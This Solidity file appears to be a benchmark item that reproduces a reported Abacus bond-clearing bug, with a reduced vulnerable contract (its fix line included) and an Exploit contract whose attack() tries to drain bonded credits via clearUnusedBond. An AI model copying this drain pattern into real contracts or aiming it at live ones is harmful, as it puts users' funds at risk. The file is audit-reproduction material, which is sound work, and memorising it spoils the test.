// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// AuditVault 48699: Abacus clearUnusedBond drains credits. Reduced local model preserves the reported state transition.

contract Vulnerable {
    // Model of CreditBonds: creditsBonds is the ETH held for bonds; a bond bought in epoch e is spent in epoch e+1 (sendToVault),
    // and whatever epoch e did not spend is cleared afterwards. advanceEpoch() stands in for the epoch clock.
    uint256 public creditsBonds; uint256 public currentEpoch = 1; mapping(uint256 => uint256) public totalCreditPerEpoch; mapping(uint256 => bool) public epochCleared;
    constructor() { bond(100); currentEpoch = 2; sendToVault(100); bond(100); currentEpoch = 3; } // report PoC: user A bonds 100 in epoch 1 and spends it in epoch 2; user B bonds 100 in epoch 2
    function bond(uint256 amount) public { creditsBonds += amount; totalCreditPerEpoch[currentEpoch] += amount; }
    function sendToVault(uint256 amount) public {
        creditsBonds -= amount;
        totalCreditPerEpoch[currentEpoch - 1] -= amount; // FIX (Abacus commits 8c971a8, 5ed34c1): spent credit leaves its epoch's total
    }
    function clearUnusedBond() external { uint256 e = currentEpoch - 2; require(!epochCleared[e], "epoch already cleared"); epochCleared[e] = true; uint256 payout = totalCreditPerEpoch[e]; delete totalCreditPerEpoch[e]; creditsBonds -= payout; }
    function advanceEpoch() external { currentEpoch++; }
}

contract Exploit {
    Vulnerable public bug;
    bool public success;

    constructor() {
        bug = new Vulnerable();
    }

    function attack() external {
        bug.clearUnusedBond(); success = bug.creditsBonds() == 0;
    }
}


